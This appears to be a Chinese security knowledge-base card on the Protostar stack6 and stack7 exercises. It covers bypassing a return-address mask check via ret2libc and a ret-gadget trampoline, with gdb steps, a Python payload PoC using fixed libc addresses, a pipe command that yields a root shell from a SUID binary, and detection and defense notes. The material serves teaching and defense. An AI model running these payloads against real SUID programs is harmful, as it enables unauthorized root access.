---
id: binary-pwn-stack-return-address-range-check-ret2libc-ret-trampoline
title: 栈溢出返回地址范围校验绕过：ret2libc 直进 system('/bin/sh')，或用 .text 中 ret gadget 两跳骗过放宽的 0xb0000000 掩码
type: scenario
domain: binary
path: binary/pwn/stack
technique: return-address-range-check-bypass-ret2libc-ret-trampoline
tags:
- pwn
- stack-overflow
- ret2libc
- gets
- return-address-check
- blacklist-bypass
- ret-gadget
- 32bit
- linux
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1077
  verified_at: '2026-12-11T23:08:03+08:00'
  notes: 已对照原文全文与60张本地图核对：stack6掩码0xbf000000、stack7掩码0xb0000000与原文源码一致，system=0xb7ecffb0、libc基址0xb7e97000、/bin/sh偏移1176511、ret gadget 0x08048383均与正文一致；stack6/7成功截图系xzfile外链未落盘，正文文字称成功，故medium合理。已修正卡内错误NX表述（原文stack5栈上shellcode可执行，说明非NX；stack6/7转libc是因返回地址校验拦截栈地址），并修正触发条件与关联措辞。dedup为new
url: /docs/binary/pwn/stack/binary-pwn-stack-return-address-range-check-ret2libc-ret-trampoline/
draft: false
kb_aliases:
- Protostar stack6
- Protostar stack7
- return address check bypass
- 返回地址校验绕过
- ret & 0xbf000000
- bzzzt 校验
- ret gadget 中转
- ret2libc 绕过栈地址黑名单
---

## 一句话结论

当存在 `gets` 栈溢出的函数在返回前用 `ret = __builtin_return_address(0)` 校验返回地址范围（如 `(ret & 0xbf000000) == 0xbf000000` 判为非法栈地址并 `_exit`）时，把返回地址改成 libc 里的 `system`（0xb7...，按掩码不落入被禁区间）并布置 `system` 的返回槽与 `/bin/sh` 参数指针即可直接 ret2libc；若掩码被放宽为 `(ret & 0xb0000000) == 0xb0000000`（libc 地址也会命中），则先在返回地址填二进制 `.text` 段内任意 `ret` gadget（地址低于 0xb0000000，能通过校验），由它把下一槽的 `system` 弹入 EIP——校验只做一次，第二跳不再受检，两跳绕过拿到 shell。

## 原理

- **校验的对象**：`__builtin_return_address(0)` 读取的是当前函数保存在栈上的返回地址本身。程序在 `gets(buffer)` 之后比较该值：stack6 用 `(ret & 0xbf000000) == 0xbf000000` 判断是否指向 0xbf 开头的栈区，命中则打印 `bzzzt (%p)` 并 `_exit(1)`；stack7 把掩码改成 `(ret & 0xb0000000) == 0xb0000000`。
- **stack6 的绕过（ret2libc）**：32 位进程里 libc 通常映射在 0xb7xxxxxx，`0xb7ecffb0 & 0xbf000000 = 0xb7000000 != 0xbf000000`，因此把返回地址覆盖为 `system` 的 libc 地址可以通过校验。i386 cdecl 调用约定下 `system` 的参数在栈上：`ret` 进入 `system` 时 ESP 指向“system 的返回地址”槽（随意填），其下一个槽即第一个参数，填 `/bin/sh` 的 libc 地址即可执行 `system("/bin/sh")`。
- **stack7 的绕过（ret gadget 两跳）**：放宽后的掩码把 libc 的 `0xb7...` 也拦下，直接填 `system` 会命中校验。选一个二进制 `.text` 段中的 `ret` 指令（如 `0x08048383`，`0x08... & 0xb0000000 = 0`）作为返回地址：第一跳通过校验并执行 `ret`，该 `ret` 从栈顶弹出下一项（真正的 `system` 地址）装入 EIP；校验代码只在函数返回前执行一次，第二跳不再检查，于是照常进入 `system`。
- **为什么转向 libc/代码段**：校验本身禁止把第一次 ret 的目标设为栈区（0xbf.../0xb... 开头的栈地址会被拦下），因此不能像 stack5 那样直接 ret 到栈上 shellcode；复用 libc 中的现成代码（`system`）即可落在校验放行的地址段（stack6），stack7 掩码放宽后需再借 `.text` 的 ret gadget 中转。校验用黑名单掩码而非影子栈，本质上只检查“第一次 ret 的目标”，因此对两跳链无效。

## 触发条件

- 32 位 ELF，存在 `gets`/`strcpy` 等无边界栈写入，偏移可测；
- 函数返回前对栈上返回地址做范围/掩码校验，非法则直接退出；
- 返回地址校验拦截直接跳回栈区，因而需转向 libc/代码段复用；无 PIE 或能获得二进制与 libc 的固定/泄露地址；
- 已知 libc 版本对应的 `system` 地址与 `/bin/sh` 字符串偏移（ASLR 未生效或已泄露基址）。

## 利用步骤

1. gdb 在 `getpath` 的 `leave` 前下断点，用递增填充观察栈，量出缓冲区到保存返回地址的偏移（案例为 80 字节）。
2. 取 libc 信息：`p system` 得到 `system` 运行时地址（如 `0xb7ecffb0`）；`i proc mappings` 得到 libc 基址（如 `0xb7e97000`）；`strings -t d /lib/libc-2.11.2.so | grep "/bin/sh"` 得到 `/bin/sh` 的文件偏移（如 1176511，十进制）。
3. 计算 `/bin/sh` 运行时地址 = libc 基址 + 偏移。
4. stack6（仅 `0xbf` 掩码）：payload = `A*80 + p32(system) + b"AAAA" + p32(binsh)`，其中 `AAAA` 占位 `system` 的返回地址槽。
5. stack7（`0xb0` 掩码）：`objdump -D ./stack7 | grep ret` 选一个 `.text` 中 `ret` 指令地址，payload = `A*80 + p32(ret_gadget) + p32(system) + b"AAAA" + p32(binsh)`。
6. 通过管道送入并保持交互：`(python exp.py; cat) | ./stack6`；SUID 程序即以 root 身份获得 shell。

## PoC

```python
import struct

buffer   = b"A" * 80                                  # 覆盖到保存的返回地址
system   = struct.pack("I", 0xb7ecffb0)               # libc 中 system 地址
ret_slot = b"AAAA"                                    # system 执行完的返回地址，随意
binsh    = struct.pack("I", 0xb7e97000 + 1176511)     # libc 基址 + /bin/sh 偏移

# stack6：直接 ret2libc（0xbf 掩码不拦 0xb7...）
print(bytes(buffer + system + ret_slot + binsh))

# stack7：掩码放宽为 0xb0000000，先经 .text 的 ret gadget 中转
ret_gadget = struct.pack("I", 0x08048383)
print(bytes(buffer + ret_gadget + system + ret_slot + binsh))
```

```bash
(python exp.py; cat) | ./stack6
```

## 变体与关联

- 关联：通用 32 位 ret2libc（先泄露 GOT 再二次利用）见 [[binary-pwn-stack-ret2libc-32bit-got-leak-libc-version-second-stage]]；无 `/bin/sh` 字符串时改用 `gets` 写 BSS 的变体见 [[binary-pwn-stack-ret2libc-no-binsh-gets-bss-two-stage]]；ret2plt 形式见 [[binary-pwn-stack-ret2plt-system-sh-local-root-service]]。
- 关联：被该校验拦下的"栈上 shellcode"路线见 [[binary-pwn-stack-suid-strcpy-ret2shellcode-nop-sled-root]]，对照可理解返回地址黑名单为何逼迫攻击者转向 libc。
- 变体：若程序只校验首跳，任何低地址（`.text`/`.plt`）gadget 都可作为第一跳，后续可接 ROP 链；64 位需额外 `pop rdi; ret` 传参并注意栈对齐。
- 边界：校验若改为影子栈（Intel CET SHSTK）或对 ROP 链完整性有硬件保护，则两跳法失效；libc 与 gadget 地址依赖具体环境，ASLR 开启时需先泄露基址。

## 检测与防御

- 检测：进程崩溃/退出前打印 `bzzzt (0x...)` 一类返回地址告警；同一程序被管道输入超长字符串（> 缓冲区）后出现异常 `ret` 目标；EDR 捕获由短生命周期进程发起的 `system("/bin/sh")` 且父进程为 SUID 程序。
- 防御：根本措施是消除 `gets` 等无边界写入并启用 Canary/PIE/ASLR 与 NX；返回地址黑名单掩码不是可靠防护，应使用硬件影子栈（CET SHSTK）或完整 ROP 缓解；对 SUID 程序做最小权限重编译与代码审计。
